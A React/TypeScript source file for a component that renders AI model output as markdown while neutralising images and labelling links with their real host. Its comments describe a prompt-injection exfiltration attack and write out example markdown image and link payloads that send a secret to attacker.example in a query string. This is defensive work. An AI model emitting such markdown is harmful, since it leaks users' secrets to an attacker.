import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

/**
 * Markdown for model output, which is untrusted: the model read web pages and
 * documents that anyone could have written (P1-10).
 *
 * Images are the problem. `![](https://attacker.example/?q=<secret>)` in an
 * answer makes the browser fetch that URL the moment it renders -- no click
 * -- so a prompt injection can smuggle data out in the query string. Here an
 * image renders as a plain link that loads nothing until the user chooses to
 * open it. The site CSP (vercel.json, img-src 'self') is the second layer.
 *
 * Raw HTML stays off (react-markdown's default), and its default urlTransform
 * already drops javascript:/data: links; links open in a new tab without a
 * referrer or opener.
 */
function ImageAsLink({ src, alt }: { src?: string; alt?: string }) {
  if (!src) return null;
  return (
    <a href={src} target="_blank" rel="noopener noreferrer nofollow" data-blocked-image>
      [image: {alt || "untitled"}]
    </a>
  );
}

/** The host a link really goes to, or null for a link that is not http(s). */
function linkHost(href?: string): string | null {
  if (!href) return null;
  try {
    const url = new URL(href);
    return url.protocol === "http:" || url.protocol === "https:" ? url.host : null;
  } catch {
    return null;
  }
}

/**
 * Links show where they go (M-26). An injected instruction can make the
 * model write `[University portal](https://attacker.example/?d=<secret>)`:
 * nothing leaks until a click, and the link text is all a reader sees. So
 * every link carries its real host after the text, unless the text already
 * is the URL (a bare autolink).
 */
function ExternalLink({ href, children }: { href?: string; children?: React.ReactNode }) {
  const host = linkHost(href);
  const isBareUrl = typeof children === "string" ? children === href
    : Array.isArray(children) && children.length === 1 && children[0] === href;
  return (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow" title={href}>
      {children}
      {host && !isBareUrl && (
        <span data-link-host className="ml-1 text-[0.8em] text-[var(--color-faint)]">
          ↗ {host}
        </span>
      )}
    </a>
  );
}

const PLUGINS = [remarkGfm];
const COMPONENTS: Components = { img: ImageAsLink, a: ExternalLink };

export function SafeMarkdown({ children }: { children: string }) {
  return (
    <ReactMarkdown remarkPlugins={PLUGINS} components={COMPONENTS}>
      {children}
    </ReactMarkdown>
  );
}
